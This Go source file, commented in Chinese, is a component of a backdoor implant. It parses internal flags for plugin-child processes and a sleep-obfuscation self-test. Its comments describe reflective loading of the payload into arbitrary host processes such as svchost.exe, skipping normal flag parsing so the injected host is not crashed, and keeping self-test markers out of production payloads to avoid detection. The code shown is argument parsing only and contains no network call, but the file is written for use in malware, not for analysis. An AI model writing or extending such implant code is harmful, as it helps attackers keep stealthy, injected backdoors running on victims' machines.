package main

// 本文件是「内部模式」参数的轻量预解析。
//
// 同一份二进制既是后门，也是自己的辅助进程入口：
//   - -run-plugin=<kind> / -run-plugin <kind>：PE 插件子进程隔离入口；
//   - -run-plugin-entry=<entry> / -run-plugin-entry <entry>：子进程要调用的导出名；
//   - -mask-test：睡眠混淆自检（只在手工空配置构建里由 flag.Parse 路径执行；
//     嵌入配置的生成载荷不响应它，避免把自检 marker 保留进正式产物）。
//
// 嵌入配置的载荷（builder 经 -overlay 注入配置）可能被反射加载进任意宿主进程，
// 此时进程的 argv 属于宿主（例如 `svchost.exe -k netsvcs -p -s Schedule`），
// 绝不能整包交给 flag.Parse：flag 遇到未知参数会 os.Exit(2)，直接把宿主带走。
// 因此嵌入配置路径跳过 flag.Parse，只在这里识别少数内部参数，其余 argv 一律忽略。
//
// 这些函数是纯函数（不读 os.Args、不碰系统调用），便于跨平台单测。

import (
	"strconv"
	"strings"
)

const (
	// defaultPluginEntry 是插件入口的缺省导出名（与 0xA8 平台口径一致）。
	defaultPluginEntry = "go"
)

// internalArgs 是内部模式参数的解析结果。
type internalArgs struct {
	// PluginKind 非空表示以插件子进程模式运行（当前仅支持 pe）。
	PluginKind string
	// PluginEntry 是插件入口导出名（缺省 go）。
	PluginEntry string
	// MaskTest 为 true 表示运行睡眠混淆自检。
	MaskTest bool
}

// noInternalMode 返回「不是内部模式」的缺省结果。
func noInternalMode() internalArgs {
	return internalArgs{PluginEntry: defaultPluginEntry}
}

// splitInternalFlag 把 argv 片段拆成 flag 名与（可能的）=值。
//
// 只接受以 '-' 开头的片段；`--name` 与 `-name` 等价（Go flag 包同样接受）。
// 不是 flag 的片段返回 ok=false，调用方忽略。
func splitInternalFlag(tok string) (name, val string, hasVal, ok bool) {
	if len(tok) < 2 || tok[0] != '-' {
		return "", "", false, false
	}
	if strings.HasPrefix(tok, "--") {
		tok = tok[1:]
	}
	if i := strings.IndexByte(tok, '='); i >= 0 {
		return tok[:i], tok[i+1:], true, true
	}
	return tok, "", false, true
}

// parseInternalArgs 只识别内部模式参数，忽略 argv 里的其它任何参数。
//
// 语法与 flag 包保持一致：
//   - 字符串参数：`-run-plugin=pe` 或 `-run-plugin pe`；`-run-plugin-entry=go`
//     或 `-run-plugin-entry go`；
//   - 布尔参数：`-mask-test`、`-mask-test=true|false`。
//
// 字符串参数缺值（在结尾，或下一个片段以 '-' 开头）时忽略该片段，不猜值——
// 宿主 argv 里出现同名参数时，这样最不容易误触发。
func parseInternalArgs(args []string) internalArgs {
	res := noInternalMode()
	for i := 0; i < len(args); i++ {
		name, val, hasVal, ok := splitInternalFlag(args[i])
		if !ok {
			continue
		}
		switch name {
		case pluginChildFlag:
			if !hasVal {
				if i+1 >= len(args) || strings.HasPrefix(args[i+1], "-") {
					continue
				}
				i++
				val = args[i]
			}
			res.PluginKind = strings.TrimSpace(val)
		case pluginChildEntryFlag:
			if !hasVal {
				if i+1 >= len(args) || strings.HasPrefix(args[i+1], "-") {
					continue
				}
				i++
				val = args[i]
			}
			if entry := strings.TrimSpace(val); entry != "" {
				res.PluginEntry = entry
			}
		case "-mask-test":
			if !hasVal {
				res.MaskTest = true
				continue
			}
			if b, err := strconv.ParseBool(strings.TrimSpace(val)); err == nil {
				res.MaskTest = b
			}
		}
	}
	return res
}

// resolveInternalMode 结合反射实例判定给出本次进程真正响应的内部模式。
//
// 反射/注入实例的命令行属于宿主进程，宿主 argv 里的 -mask-test / -run-plugin
// 都不可信：前者会让宿主反复做睡眠混淆自检，后者会让宿主去读 stdin 等插件
// 载荷。因此反射实例一律不响应内部模式；PE 插件在反射实例里走进程内回退，
// 本来也不需要 -run-plugin 子进程。
// 说明：MaskTest 字段仅保留给解析层单测/手工 build 的语义参考；嵌入配置分支
// 只消费 PluginKind（见 main.go）。
func resolveInternalMode(args []string, reflected bool) internalArgs {
	if reflected {
		return noInternalMode()
	}
	return parseInternalArgs(args)
}
